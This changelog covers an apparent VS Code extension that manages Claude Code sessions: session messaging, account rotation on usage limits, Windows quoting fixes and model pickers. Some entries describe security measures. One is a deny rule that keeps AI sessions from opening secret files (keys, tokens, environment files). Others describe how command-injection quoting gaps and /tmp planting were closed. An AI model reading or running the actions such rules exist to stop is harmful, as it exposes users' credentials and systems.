# Changelog

All notable changes to **AIOS Glass** are documented here. The format follows
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and the project adheres
to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

## [0.7.2]

> **Go with agents reads today's list the same way as the AIOS App, and a new session gets its first message.** Alongside the AIOS App 0.23.0 and framework v0.8.29. Open VSX updates Glass for you.

### Changed
- **The Home and Files panels bring their own fonts** (#113). They look the same with no connection, and they ask no other computer for a font.
- **After an account change, the notice about sessions that stopped on the usage limit counts right** (The-AIOS/aios-app#465). One session reads as one. If none could be resumed, it says so, and what to type.
- Glass no longer sets `CLAUDE_CODE_FORCE_SESSION_PERSIST` in its terminals (#74). Claude Code doesn't read it, so nothing changes for you.

### Fixed
- **Go with agents reads today's list the same way as the AIOS App** (The-AIOS/aios#408).
  - Each task shows as you wrote it, hyphens included, without the "(→ agent: …)" behind it.
  - The agent is the one named after `agent:`, not a project linked earlier on the line.
  - A command with its argument inside the backticks, such as `/aios:ingest https://…`, is in the list.
  - A task you finished in another section is off the list. One you rescheduled (a strike with new text beside it) stays on it.
  - A line has to say `agent:` before the name, as `/aios:today` writes it. `→ [[deck-builder]]` alone is no longer in the list.
- **A message to a session that has never had a prompt is typed there and confirmed** (#107). Before, it came back as undelivered.
- **On Windows, a line with quotes in it arrives whole.**

## [0.7.1] — 2026-12-28

> **Your unsent text stays yours, and a session that stops on the usage limit goes on with your next account.** Alongside the AIOS App 0.22.0 and framework v0.8.28. Open VSX updates Glass for you.

### Added
- **When a session stops on Claude Code's usage limit, Glass switches to your next available account and tells the session to continue** (#90). It does this for the sessions in this window's terminals, and each one gets one `continue`, also when something else changed the account. A session you prompted again yourself gets none, and neither does a session without a name. Glass follows your rotation setting: if rotation is off or paused, or an account changed in the last 15 minutes, it switches nothing. If no other account is available, it says so, with the time the limit resets. Text about a usage limit in a reply or in a file triggers nothing.

### Changed
- **A message from another session waits for as long as your session's input box holds text you haven't sent** (The-AIOS/aios-app#433), and your text stays as it is. Once the box is empty, the message goes in. After 24 hours it is no longer sent: it is kept as not delivered, with the reason. Claude Code's own grey suggestion doesn't count as your text.
  - Glass can't always see the input box: after a window reload, in an editor older than VS Code 1.93, or with shell integration off. There, a message waits only while you are at that terminal, for three minutes at most. Then it is typed, even if the box holds text you haven't sent.
- **Agents can handle is about today** (#101). The number on the button, the list behind it and the 🚀 mark read today's note only. With no note for today, the number is 0 and nothing starts.
- A spawn request's `advisor` field is still accepted and has no effect (#96).

### Fixed
- **On Windows, the Files view works in subfolders** (#100, #105). A folder's sort order reaches the folders inside it, search matches names and shows the folders above each match, a changed file gets its Git colour without closing its folder, and the view opens down to the file you have open. The left arrow goes to the parent folder, and a refresh keeps your folders open.
- **A replaced message is archived with the name of the message that replaced it** (#99), also when two are replaced at the same moment.

## [0.7.0] — 2026-12-23

> **Your own settings decide where Glass finds the framework and how it starts Claude Code, and a Remote Control reconnect is no longer reported as undelivered.** Alongside the AIOS App 0.21.0 and framework v0.8.27. Open VSX updates Glass for you.

### Changed
- **The framework folder and the Claude Code command come from your user settings only** (#89). `aiosGlass.frameworkPath` and `aiosGlass.claudeCommand` are read from your user settings, or their defaults, never from a workspace's settings. A workspace whose `.vscode/settings.json` or `.code-workspace` file still sets one gets a notice at each start, saying Glass ignores it there. If you set either in a workspace, set it in your user settings instead.
- **The default-model picker offers Opus 5.6 and Sonnet 5.6**, each with a 1M-context entry, the same list as the AIOS App. With framework v0.8.27 they are listed as the current models, and Opus 5.5 and Sonnet 5.5 move down to the previous generations. With an older framework, 5.5 stays current and 5.6 is listed after it. Your current default does not change.

### Fixed
- **A Remote Control reconnect is no longer reported as undelivered** (The-AIOS/aios-app#288). Claude Code 2.1.347 and later writes no transcript record for `/remote-control`, so a reconnect sent through the spawn inbox was marked undelivered 30 minutes later although it had worked. A bare `/remote-control` now counts as delivered once Claude Code's session registry shows Remote Control attached. A reconnect for a session that is already attached again ends without typing, so it no longer opens the Remote Control panel. A `/remote-control` with text after it is a message to Claude, and is delivered like any other.
- **A message to a name that two running sessions share is typed into neither.** It is reported as undelivered, in the same words as the AIOS App, and says so when it had already been typed once.
- **A message sent over the session bus is typed as a message, never as a shell command.** The session bus passes on messages, commands from the plugins in your AIOS, such as `/aios:today`, and `/remote-control`, `/model`, `/rename` and `/compact`. Any other slash command is refused, and the reason is saved with the undelivered message.

## [0.6.0] — 2026-12-15

> **Nothing you send to a busy session is lost, and a session can show you a file in a Glass tab.** Glass now runs the shared package for the rules it and the AIOS App both follow, built from the same code the App runs. Alongside the AIOS App 0.20.0 and framework v0.8.25. Open VSX updates Glass for you.

### Added
- **Nothing you send to a busy session is lost** (The-AIOS/aios-app#266). Several messages from one sender to a session that is working are all delivered at its next idle: the oldest carries the newer ones as one message, sent by payload file, each part under a header Glass writes with a marker made for that message, at most 10 parts and 64 KB, the rest on the next turn. A message replaces a waiting one only by naming its file in `"replaces"`, and only when it is from the same sender to the same session. A carried message leaves the inbox as `_archive/<name>.json.batched`, and a replaced one as `.superseded`, both owner-only. Glass now writes the same spawn-inbox README as the AIOS App, from the shared package, with your Claude Code folder in its paths.
- **A session can show you a file in a Glass editor tab** (spawn-inbox contract 5, the `open` verb; The-AIOS/aios-app#198). A session that used to open a note with the system opener, which handed it to whatever app your computer has for `.md`, asks Glass instead. The file opens as a read-only copy, with a lock and a line saying why it cannot be written; "Open to edit" in the title bar opens the real file your usual way. Glass keeps your cursor where it is, never brings its window forward, and never reloads the copy from disk. Only files inside the framework folder (your vault included) can be opened this way, and never a secret by its name (environment files, keys, tokens, anything under `.git`, `.obsidian` or `agent-secrets`), a binary, an executable, or a file with a second hard link; a session gets five a minute. Images open in VS Code's own image preview; a PDF is refused, since Glass has no viewer of its own that keeps one inert. "Open to edit" checks the file again first, and opens nothing if it changed. The framework folder is read when the window starts: after changing it, reload the window. The rules are the framework's `inbox-contract-5.md`, decided by the shared `@the-aios/surface-core/openRequest`, the same code as the AIOS App. The spawn-inbox README is the shared text, stamped contract 5, now that both surfaces ship the verb.

### Changed
- **Glass runs the shared package, `@the-aios/surface-core`, where it kept its own copies.** The 26 files in `src/core/` were copies of AIOS App files, held in step by digests compared across the two repositories. They are gone: Glass depends on an exact version of the package (0.1.0), published from the same code the AIOS App runs. Nothing you would notice changes. The `.vsix` now carries its one runtime dependency, and CI fails if it is missing or if anything else from `node_modules` rides along (The-AIOS/aios-app#228).

## [0.5.21] — 2026-12-12

> **Sessions started from the bus or from Glass get their text whole, with no question in the way.** A fix release, alongside the AIOS App 0.18.3 and framework v0.8.24. Open VSX updates Glass for you.

### Fixed
- **A long resume prompt sent through the bus starts its session without a trust question.** When a `resume` carried a long or multi-line prompt, Glass started Claude Code reading it from a new handoff folder, which Claude Code first asks to trust, with nobody at the terminal to answer. On macOS and Linux the shell now reads the file into the prompt, so the session gets the prompt itself and no folder is added. On Windows, and for a prompt over 100 KB, the session still reads the file, as before. The log says which way it went. Part of The-AIOS/aios-app#212 (#77).
- **A resume prompt reaches its session as its prompt, whatever it starts with.** A prompt that starts with `-` now goes by file, however short; a dash anywhere else is typed as before (#78).
- **Windows: text Glass types into a new session arrives whole.** When the terminal's shell would split it (in PowerShell a `"` or a trailing `\`; in Git Bash, through npm's `claude.cmd`, any of `" % & | < > ^ !`), Glass writes the text to a private file in `~/.aios/run` and the session reads it from there. Text that starts with `-` goes by file in every shell. Fixed commands such as `/aios:today` are typed exactly as before, and macOS and Linux are unchanged. If the file cannot be written safely, nothing is typed and Glass says so (The-AIOS/aios-glass#72).

### Changed
- The publish tools (`tools/ovsx`, `tools/vsce`) install minimatch 11.0.11; the packaged extension is the same, entry for entry (The-AIOS/aios-glass#79). CI downloads its build artifacts with `actions/download-artifact` 8.

## [0.5.20] — 2026-12-04

> **Terminals you open from Glass start clean.** A fix release, alongside the AIOS App 0.18.2; framework v0.8.22 or later. Open VSX updates Glass for you.

### Fixed
- **A session started in a terminal you open from Glass shows in the sessions list again, when your editor was itself started from a Claude Code session.** Such an editor hands its terminals that session's variables. In a terminal opened with the New Terminal command, Home's terminal button or the Files view's "Open terminal here", a `claude` then ran as the outer session's child. It kept no transcript and could not be resumed, and it had no entry for the sessions list or the bus. Glass's own session terminals already cleared this. Now every terminal Glass opens removes `CLAUDE_CODE_CHILD_SESSION` and `CLAUDE_AGENT_NAME` from what it inherits, as the AIOS App does for its panes. Your shell profile is unchanged (The-AIOS/aios-glass#70).

## [0.5.19] — 2026-12-02

> **Choose when accounts rotate, list the sessions the App lists, and a model picker that follows the framework.** Parity with the AIOS App 0.18.1; ships with framework v0.8.22, which the rotation setting needs; the picker reads the framework's models from v0.8.21 on. Open VSX updates Glass for you.

### Added
- **Account rotation in the cog menu.** Where the quota watcher rotates (the 5-hour and weekly limits, 50 to 98 %) and whether it rotates on its own are now one setting kept by the framework (The-AIOS/aios#430). The cog menu shows it under Account and changes it through the framework's own command, as the AIOS App does in Settings; Glass stores nothing. A value set on the computer outside Glass is shown, not editable. The entry is always shown: with a framework that does not offer the setting, it says the framework needs updating, and choosing it says so again.

### Changed
- **Glass can list the same sessions as the AIOS App.** A new cog choice, *Sessions listed* (`aiosGlass.sessionScope`): `all` (the default) keeps listing every session that is not headless or background, as before; `app` makes Home, the attention bell, the session picker and "Close sessions" show a session only when it is yours by the App's rule: it runs in a terminal of this window, or it is a primary session from `USER.md`, or the inbox messaged it in the last 14 days, or it runs inside the framework, one of the App's workspace folders, or a folder open in this window. With `app`, a Claude session started elsewhere (in another terminal app inside `~/code/x`, or by a script or a build session) no longer appears or rings the bell. What is shared shows in every window; each window adds its own terminals and folders, so two windows with different folders can count differently. The inbox (`send`, `kill`, `resume`) still reaches every session. A session of the editor's own Claude extension has no terminal, so it counts only through the other rules (as in the App). Part of The-AIOS/aios-app#226.
- **Windows: if your editor's default terminal is Command Prompt, the terminals Glass opens for sessions now open in PowerShell.** Glass types each session's command for PowerShell, and Command Prompt reads that quoting differently, so a task holding `&` could run a command of its own. Your default terminal stays as it is for the terminals you open; a default of PowerShell or Git Bash is kept for Glass's terminals too. On macOS and Linux, a default shell other than bash, sh, zsh or dash (fish, for example) opens Glass's session terminals in zsh, or bash (The-AIOS/aios-glass#62).
- **The default-model picker's current models come from the framework, as in the App.** The picker copied the App's fixed list, so it offered one generation's models only. It now reads the framework's own list (read in the background, kept for five minutes), so a new model shows up without a Glass update; the App's names stay for what the framework does not list (the 1M variants and the previous generation). With no framework answer, the App's own list stands alone; it now names Fable 5.2 first, and Fable 5.1 stays with the previous generation. `core/modelLadder.ts` is byte-identical with the App's.
- **On Windows, a session's handoff folder lives under `%USERPROFILE%\.aios\run`, as on macOS and Linux,** so the one-time trust for that folder covers every handoff. Old `%TEMP%\aios-handoff-<hex>` folders are swept, and nothing else. Byte-identical with the App's copy.
- Glass is published to Open VSX with trusted publishing: the release workflow holds no stored token.

### Fixed
- **Windows: Ask AIOS reaches Claude whole on Windows PowerShell 5.1.** The intent went in ASCII double quotes, which Windows PowerShell 5.1 (and pwsh, for npm's `claude.cmd`) passes on unescaped, so Claude got the request in pieces. The intent now sits in typographic quotes, and a task, prompt or intent that would still not arrive as written (its own `"`, a trailing backslash) goes by file, as long ones already do.
- **Windows: a Git Bash terminal gets Git Bash quoting.** With Git Bash as the editor's default terminal, Glass quoted for PowerShell, so `don't` arrived as `dont`. Each terminal Glass opens remembers its shell, and every line typed into it later is spelled for that shell. Through Git Bash into npm's `claude.cmd`, a prompt holding `"`, `%`, `&`, `|`, `<`, `>`, `^` or `!` goes by file. WSL's `bash.exe` is not Git Bash: with it as the default, Glass's terminals open in PowerShell.
- **Windows: the Explorer's "insert path" types only into a terminal Glass opened.** Any other terminal may be Command Prompt, where a file name holding `&` would run, so the path is copied instead and the status bar says so. Likewise, a command Glass runs in a terminal it did not open starts in a Glass terminal of its own. Terminals opened before this update count as not Glass's. macOS and Linux are unchanged.
- **With `CLAUDE_CONFIG_DIR` set, the spawn-inbox README and the default-model picker name the folder Claude Code really uses**, not `~/.claude`.
- **A terminal is tied to a session only when a fresh process table proves it.** The ledger that remembers which terminal holds which session recorded a new binding from a process table up to 15 seconds old; on Windows a reused process id could tie a session to your own terminal, which a later kill would then close. A new binding now needs one fresh read; one already held is refreshed as before. Parity with the App's kill rule.

## [0.5.18] — 2026-12-01

> **The bus drops nothing in silence, the day's nudges ask the right question, and Glass follows `CLAUDE_CONFIG_DIR`.** Parity with the AIOS App 0.18.0; ships with framework v0.8.21. Open VSX updates Glass for you; the new build runs after you restart the IDE.

### Changed
- **The account swap button follows the framework's numbers.** The Home panel offered "Swap to …" at 5h 95% / 7d 99% from numbers of its own, while the quota watcher rotates at 98%. It now offers it where the framework says (`swap_offer_at` in `claude-switch --availability`: the watcher's threshold minus 3, in both windows), the same rule as the AIOS App. While the watcher is paused, the button says until when. With a framework that does not send those numbers yet, Glass keeps its previous 95/99 and says so once in its log. After a swap, the account list is asked again at once.
- **A session started with no model asked for runs on your own default model, as in the App.** Glass starts sessions through the framework's `spawn`, which pins its own model (Opus with the 1M context) unless a tier or a model is given. So a spawn request with no `tier` and no `model`, and every session started from Glass's own buttons (a new agent, go with agents, onboarding, the builder), ran that pinned model, while the App started the same thing on your default model, the one a plain `claude` starts. Glass now tells `spawn` to start with no model (`--inherit-model`), so both surfaces start the same. If you export `CLAUDE_MODEL` in your shell to choose what `spawn` starts, it no longer applies to these sessions: a plain `claude` does not read it; set your default model instead, or ask for a `tier` or a `model`. `"tier":"judgment"` still starts the pinned model. This needs a framework whose `spawn` knows the flag (`/aios:update`, then a new terminal): Glass reads the installed wrapper, and with an older one it starts the pinned model as before and says so in its log. A `spawn` you type in a terminal is not changed.
- **"Open today's note" no longer creates the note.** When today had no note, the `⌘⌥G Y` chord wrote a file with one heading line. That file was enough for the "Plan your day" nudge to stop showing, and in the evening Glass asked you to close a day that was never planned. Glass now opens the note when it exists and otherwise offers **Plan your day**, which runs `/aios:today` in your primary session: the same choice the AIOS App makes. A day in the calendar is still clickable only when it has a note, so opening a day never creates one. Part of The-AIOS/aios-app#226.
- `core/frontmatter.ts`, `core/toolUse.ts` and `core/routineHealth.ts` are byte-identical to the AIOS App's copies again (the third differed only in a comment). Step 1 of The-AIOS/aios-app#228.

### Fixed
- **"Plan your day" asks whether the day was planned, not whether today's note exists.** A session block from `/close-session`, a close-day, or post-its harvested from a killed session each create today's note, and from then on the nudge never asked to plan the day. It now looks for a section `/aios:today` writes (`## Rhythm`, `## Today I ship`, `## Parking lot`, `## Claude's take`, `## Agents can handle`, or a first run's `## Recommended next step`). **Behaviour change:** if you keep a daily note without running `/aios:today`, the Home nudge now says "Plan your day" every morning until 15:00. From 15:00 nothing changes: closing sessions, then closing the day from 17:00. A closed day is never asked to be planned. On Mondays and Tuesdays an unplanned day shows "Plan your day" ahead of the `/7plan` nudge until 15:00. The ✕ on the nudge hides it until the window reloads; the cog's "Ritual nudges" turns all nudges off. The rule is a new shared module, `src/core/dayPlanned.ts`, which the AIOS App takes with `sync-core`.
- **A task that mentions closing the day no longer silences the evening reminder.** The day counts as closed only when today's note carries the `## Close of Day` heading that `/aios:close-day` writes, the same line `/aios:today` checks. Before, the words anywhere in the note were enough, so `- [ ] Prep close of day review` turned the reminder off. Same rule as the App.
- **Harvesting a killed session's post-its never loses the day's note or the post-its.** The harvest used to read today's note, rebuild it and write it whole: a note that existed but could not be read was replaced by the post-its alone, and a block another session appended in between was dropped. It now appends, and a note it cannot read is left untouched. With no vault to write to, the post-its used to be cleared anyway; now they are kept.
- **A bus request addressed to a surface that is not running is retired, as the inbox README says.** A request with `"surface":"app"` while only Glass was open stayed in `~/.aios/spawn-inbox/` for good: Glass decided what to do with a request only when a file event arrived for it or at startup, so a request it skipped was never looked at again and the ten-minute retirement was never reached. Glass now looks at the waiting requests once a minute, through the same code path as a file event, and the request becomes a `.undelivered` dead letter between ten and eleven minutes after it was written. The same pass picks up a request whose file event was lost, and leaves alone a request written in the last five seconds, which may still be being written. The dead letter now names the addressee and says whether it was running (The-AIOS/aios-app#218).
- **A `kill` to the name a session had before it was renamed reaches it.** Claude Code keeps a renamed session's earlier names in its registry; Glass did not read them, so a bus `kill` to the old name found no session. It now does, as the AIOS App does: the current name always wins, the old one is used only when exactly one live session ever carried it, and the log names both. Part of The-AIOS/aios-app#226.
- **A spawn request's tier is resolved by the framework, and an unknown one is refused.** Glass kept its own list of tier names, matched with exact case. A name it did not know (`Fast`, or one the framework adds later) left the request with no model, and the worker started on the default one with nothing said. Glass now asks the framework's `resolve-tier`, as the App does, and has no list of its own: a tier that script does not know becomes a dead letter that lists the valid ones (The-AIOS/aios-app#230). A request that names a tier is also refused, with the reason, when the script cannot be asked at all: a framework that does not have it yet (run `/aios:update`), or no bash for the editor to run it with (Windows: Git for Windows). Such a request used to be passed to the `spawn` wrapper unchecked.
- **A `model` the request names is passed or refused, never dropped.** One shape decides (letters, digits, dot, dash, underscore, optionally ending in `[1m]`), the same as in the App: an id ending in `[1m]` now passes, and a value outside the shape becomes a dead letter that names the field.
- **On Windows, a session started with a model, an effort or an advisor starts.** Glass typed `spawn --model …`, `--effort …` and `--advisor …` into PowerShell, whose `spawn` takes `-Model`, `-Effort` and `-Advisor`. PowerShell reads `--model` as the worker's name and refuses the rest of the line, so no worker started. Glass now types the PowerShell spelling on Windows. The lines it types are also quoted for the shell that runs them: a task or prompt holding an apostrophe (`don't`, `don’t`) used to break the line in PowerShell (The-AIOS/aios-glass#58).
- **A `kill` for a session that already ended closes the terminal it left, and opens no other.** After `/exit` a session's terminal stays open at a shell prompt. A bus `kill` arriving then found no session, so Glass opened a new terminal running `spawn-kill <name>`, which found nothing to kill: the old tab stayed and a "kill <name>" tab appeared beside it. Glass now remembers which session each terminal last held (by the terminal's shell process, never by its name) and closes that terminal. If something is still running in its shell, or what runs in it cannot be read, or you renamed the tab, it is left open, the log says which, and the request is left on disk as not done. What runs in the shell is read fresh, just before closing; on macOS and Linux only what runs on the shell's own terminal counts, so the worker a zsh-async prompt such as Pure keeps on a terminal of its own does not, while a job you stopped with Ctrl-Z or sent to the background still does. A session that left no terminal in this window is logged as "nothing to close" and nothing is opened. Terminals that were already open before updating Glass are known only once a live session is seen in them; a session that ended in one before that is not closed by a kill. The memory is per window: a kill handled by another Glass window closes nothing there and says so.
- **A session in another window is no longer mistaken for a terminal here with a similar name.** Glass finds a session's terminal by its process tree. When that found nothing it fell back to any terminal whose name merely contained the session's name, so with `ingest` running elsewhere and a terminal called `ingest-notes` here, a bus `send` was typed into `ingest-notes` (and never handed to the window that held the session), and "Close sessions" could capture and dispose it. Without a process-tree match the answer is now "not in this window". Only when the process table cannot be read at all is an exact name accepted, never a partial one, and then only to show the terminal (#40).
- **"Close sessions" waits for a session that stops to ask you something.** With "Kill the terminals" on, a session that asked for a permission halfway through its capture counted as finished and its terminal was closed with the capture unfinished. Finished now means idle; a session that needs you stays open, and so does one in any other state, which is named when the wait times out. Sessions are tracked by session id, so two with the same name no longer share one status (#40).
- **Windows: the process table is read through PowerShell, at most every 15 seconds.** It was read with `ps`, which Windows does not have, so there the name match was the only thing that worked. A table is reused for up to 15 seconds by what only looks (the 3-second feed that notes which terminal holds each session, revealing a session's terminal, the send loop's check that a session's terminal is in this window, a resume), rescanned sooner when a listed session is missing from it, and forgotten after a kill or a terminal close; the AIOS App froze on one scan per poll. Anything that types into a session's terminal or closes it (a send, an interrupt, a kill, close-session, "Close sessions" with one read for all of them, a command run in your primary session) reads the table fresh, because a pid Windows has reused since the last scan is still listed under its old parent. Not yet run on a Windows machine. If the table cannot be read, an exact name is used only to show a terminal, never to type into one or close it.
- **Glass follows `CLAUDE_CONFIG_DIR` everywhere.** With the variable set, Glass read the session registry, the quota cache, Claude's global settings, the signed-in account and the installed skills from `~/.claude`, where Claude Code was no longer writing, while its resume index followed the variable. It listed no live session, and a `resume` could open a second copy of one that was already running. Glass now resolves the folder in one place, the same rule as the AIOS App. One file stays in `~/.claude`: the marker for the statusline's "swapped account" banner, because the framework's statusline reads it only there. Nothing changes when the variable is not set. Part of The-AIOS/aios-app#226.
- **The default-model picker offers the same models as the AIOS App.** It listed a model generation behind (Opus 4.8, Sonnet 4.6, Haiku 4.5). It now offers exactly the App's list: Fable 5.1, Opus 5.5 and Sonnet 5.5 (these two with and without 1M context), Haiku 5.5 and the previous generation, plus the extra models Claude Code lists for your account and the model you have set, if no list carries it. Only the `additionalModelOptionsCache` key is read from `~/.claude.json`. Part of The-AIOS/aios-app#226.
- **Agent, skill and command descriptions read their quotes right.** A description written in YAML single quotes with a doubled apostrophe (`'in the user''s voice'`) showed both apostrophes in the pickers; it now reads "the user's voice", and `\"` inside double quotes reads as `"`. Nine bundled agents and one skill are written that way. Same `core/frontmatter.ts` as the AIOS App since 0.15.2.
- **The "used" chip on a session row survives a compaction.** When a session compacts, Claude Code stores the summary as a user record; Glass took it for a new prompt and cleared the chip. It is no longer counted as one. Same `core/toolUse.ts` as the AIOS App since 0.15.0.
- **"Let Claude help" in the Health card names the health script where it lives now** (`hooks/pipeline/aios-health.py`).

### Known gap
- **The *Agents can handle* count can differ from the App's.** The AIOS App 0.18.0 reads that section by the framework's shared cases; Glass still uses its own parser, so on a note whose routes it does not recognise, Glass's badge counts fewer tasks than the App's. Glass moves to the shared cases with the shared core package in a later release.

## [0.5.17] — 2026-11-22

> **Glass in French, and Claude's language as its own choice.** Parity with the AIOS App 0.17.0.

### Added
- **French (Français) interface language.** French catalogs for the Home panel (`media/i18n/strings.fr.json`), host popups (`l10n/bundle.l10n.fr.json`) and command titles (`package.nls.fr.json`), plus `fr` in the `aiosGlass.language` setting and the cog menu's language picker. Dates in the panel use `fr-FR`. Contributed by a member of the community (#36).
- **Claude answers in: its own choice.** The cog menu has "Claude answers in", under Claude: the language you write in (the default, nothing written) or one language for every session started from your vault, kept in the vault's local Claude settings. Changing Glass's language never changes how Claude answers: Glass asks once whether Claude should match, and does nothing unless you say yes. A value set in Claude's own settings is shown and only changed if you pick another; a settings file that does not parse is never rewritten. Same module as the AIOS App.

### Fixed
- **A nudge names the agent it suggests** ("Run /agent explainer", not "Run /agent"), reads plainer, and the reminder to close your sessions shows only in the afternoon. Parity with the App.

## [0.5.16] — 2026-11-06

> **The framework update check waits long enough on a slow connection.** Parity with the AIOS App 0.15.0.

### Fixed
- **A slow but working connection no longer reads as "the server didn't answer".** The check that compares your framework with GitHub now allows 20 seconds instead of 8, the same as the App, so it reports a real answer on a slow network instead of a timeout (#34).

### Added
- **Spawn requests may name a tab group.** The inbox accepts an optional `group` on `spawn` and `resume` (the AIOS App 0.15.0 opens the session inside that group). Glass has no tab groups: when the App is running the request is left to it, otherwise Glass starts the session and logs that the group was not applied. Never a refusal.
- **Each computer launches its own primary identity.** When `USER.md` lists several primary identities (one per computer), Glass launches the one chosen for this computer in the AIOS App's Settings, read from the machine-local `~/.aios/app.json`; with no choice, the first row as before.

## [0.5.15] — 2026-11-02

> **Glass never starts a second session under a name a live session already holds.** Parity with the AIOS App 0.14.1.

### Fixed
- **A named session is not started twice.** Before starting a ritual or a session under `--name`, Glass checks the live sessions. If one outside this window already holds that name, Glass says which (with its pid) and starts nothing; if it is one of its own terminals, Glass reveals it. A resume is never blocked. The name check is shared core with the App (#95).

### Docs
- `CONTRIBUTING.md` opens with the framework's guide and keeps only what is specific to Glass: search before building, issue titles as `Area: what changes`, which changes belong here, and `npm test` plus `npm run smoke` as the gates. `CLAUDE.md` and a new `AGENTS.md` carry the same short block; the issue templates prefill `<area>: `.
- Internal tracking keys are gone from comments, test names and docs, and a test keeps them out (#31).

## [0.5.14] — 2026-11-01

> **A session resumed by an old name is refused with its new one, and a request Glass cannot honour says so by name.** Parity with the AIOS App 0.14.0 bus rules.

### Changed
- **The account menu and the swap button ask the framework who can take you.** They read `claude-identity.sh switch --availability`, so an account with an expired login or still capped is no longer offered as the next destination, and the menu shows each account's usage and renewal date. With an older framework they read `USER.md` as before.

### Fixed
- **The account list and the swap use Git Bash on Windows, never WSL's `bash`.** The same resolver as the App. A machine with WSL enabled found WSL's launcher first, which cannot open the framework's script, so the account list vanished.
- **A broken account list says so.** When the framework cannot answer, the cog menu keeps its Swap entry, marked, and opening it shows why; before, every account just disappeared. The menu asks the framework only the first time, so it no longer waits on it at every open.
- **A `resume` with `cwd` or `addDirs` to a session that is already running is delivered**, as the App does: those fields only matter when a session starts. And a request only the App can launch is handed to the App when it is running, instead of dead-lettered.
- **A resume under a stale name is refused, naming the current one (AI-228).** Before reopening a session, Glass reads the transcript's own tail; if the session now answers to another name, the request is dead-lettered with that name instead of reopening it under the old one, where its terminal and tab would disagree and messages to either would be lost. `core/resumeTarget.ts` and `agents/resumeIndex.ts` stay byte-identical with the App's, hashes pinned in both repos.
- **`addDirs` is refused by name, like `cwd`.** The App's bus takes extra folders for a session (`--add-dir`); Glass opens sessions without them, so a request carrying a non-empty `addDirs` is dead-lettered naming the field, and an empty list means none, as on the App.

### Docs
- The inbox README Glass writes names `addDirs` and the stale-name refusal.

## [0.5.13] — 2026-10-28

> **The bus never re-types a message it cannot verify, and a closed session stays closed.** The send and liveness fixes mirror the AIOS App's; the `--add-dir` helper is shared core.

### Added
- **Greek (Ελληνικά) interface language.** Greek catalogs for the Home panel (`media/i18n/strings.el.json`), host popups (`l10n/bundle.l10n.el.json`) and command titles (`package.nls.el.json`), plus `el` in the `aiosGlass.language` setting and the cog-menu switcher. `auto` picks Greek when the IDE display language is Greek. Translated from the English catalogs and reviewed by a native speaker. (#26)

### Fixed
- **A message is never typed twice because a transcript could not be read.** A send verified itself by reading the target's whole transcript; a very large one (past ~512 MB) could not be read, the failure counted as "not delivered yet", and an idle session could get the same message again. A send now reads only what the transcript gained since it started. If it still cannot read it, the message counts as typed once, unverified, and is not typed again. A request file deleted while it waits is no longer typed either. (AI-223)
- **A closed session no longer looks live when its process id is reused.** A session counts as running only when the process holding its id started when Claude Code recorded (`procStart`). Without that record, the old check still applies. This mostly affected Windows, where process ids are reused quickly. (#78 on the App)
- **A spawn or resume asking for `cwd` is refused, not opened in the wrong folder.** Only the App supports `cwd`. Glass used to open such a session in the framework root without saying so; it now dead-letters the request, names the field, and says to pin `"surface": "app"`. The inbox README says the same.
- **A session told to read a task file is allowed to read it.** With Claude Code's `blockReadsOutsideWorkingDirectories`, a resumed session or the Health card's help session could not open its task file in `~/.aios/run`. Those launches now pass `--add-dir` for that file's own folder. A spawn with a long task also grants its folder through the `spawn` wrapper (`--add-dir`, or `-AddDir` in PowerShell), but only when the installed wrapper accepts it (canonical v0.8.13+). Glass reads that from the wrapper block in the shell's startup file. An older wrapper would take the flag as the worker's name, so it gets today's command unchanged. (aios#231)

### Security
- **A handed-over file sits alone in its own private folder.** Granting the run dir with `--add-dir` would have given a worker read and edit access to every other session's task file and to `run/setup` scripts a surface executes (on Windows, the whole temp folder). Each spawn, resume and health-help file is now written into a fresh `0700` folder holding only that file, and only that folder is granted. Folders older than a day are removed when Glass starts.

### Docs
- README: installing from Open VSX, and the spawn inbox's four verbs (contract 4). `CLAUDE.md` no longer says Glass depends on Foam: it is recommended, not required. (AI-219)

## [0.5.12] — 2026-10-16

> **Ask AIOS names a session for the identity you ask for, and the bus says each problem once.** Ships alongside the AIOS App's v0.12.0; the naming rule and the name matching are shared core, identical on both surfaces.

### Added
- **Ask AIOS picks today's session when you name a daily identity.** A USER.md identity whose name carries a date pattern (`atlas-TT-MM-JJ`, `daily-DD-MM-YY`) is used when the intent names it: "start atlas" opens `atlas-16-10-26`. Plain identities (`buddai`) are never auto-picked, since the intent is usually about the live session of that name, and a name already running is never reused. (aios-app#66)

- **A name you say for the session wins.** "run a session named rumi …" opens `rumi` (likewise "una sesión llamada…", "uma sessão chamada…", "eine Sitzung namens…"). The phrase counts only after a session word, so "prepara la llamada con Acme" (a phone call) or "the doc called Q3 plan" never names a session; a name already running gets `-2`.

- **The Health card lists your scheduled jobs** from canonical v0.8.12's status files (`~/.aios/health/`), with the App's rules: a job past its deadline reads "no result since …", one never completed says so, a broken file is shown. When anything is not green, **Let Claude help with these** opens a `health-help` session briefed with what is wrong; it asks before every command and never edits a status file to look green. Every row's detail now shows on hover, so the card reads as a list of names and colours. (aios-app#27)

### Security
- **Task and prompt files are private.** A spawn's or resume's long task was written to a fixed name in the temp directory, which on Linux is the shared `/tmp`: another local user could plant the file, or a symlink at its path. They now go to `~/.aios/run` (private, ownership-checked, written fresh; never a fallback to `/tmp`), matching canonical v0.8.12. Windows keeps its per-user temp directory.

### Fixed
- **Session names keep their letters.** Accents are folded instead of dropped: `für` becomes `fuer`, `canción` becomes `cancion`; filler words in Spanish, Portuguese and German are dropped like English ones ("Prepara el reporte semanal" → `ask-prepara-reporte-semanal`). (aios-app#66)
- **A dead letter is announced once.** The five-minute sweep re-logged every undelivered message and re-showed the warning for as long as it sat on disk; each is now reported once per session. (aios-app#65)

## [0.5.11] — 2026-10-11

> **Glass follows your editor's colours, and the bus is honest in both directions.** Ships alongside the AIOS App's v0.11.0; every change to the shared bus is identical on both surfaces.

### Added
- **Theme `auto`, now the default.** The Home and Files panels follow the editor's light or dark theme, live as it changes (⌘K⌘T, or the OS through `window.autoDetectColorScheme`). Before, VS Code's stock Light Modern showed a dark Home panel. Picking with the sun/moon still stores your choice.
- **Every bus message carries its provenance.** Before typing a `send`, a bus `spawn`'s first prompt or a bus `resume`, Glass records the text's fingerprint in `~/.aios/bus-sent.jsonl`, in canonical `bus_log.py`'s format, so the provenance hook labels it as delivered rather than typed. The fingerprint is ported from `bus_log.py` and pinned by test vectors generated from it.
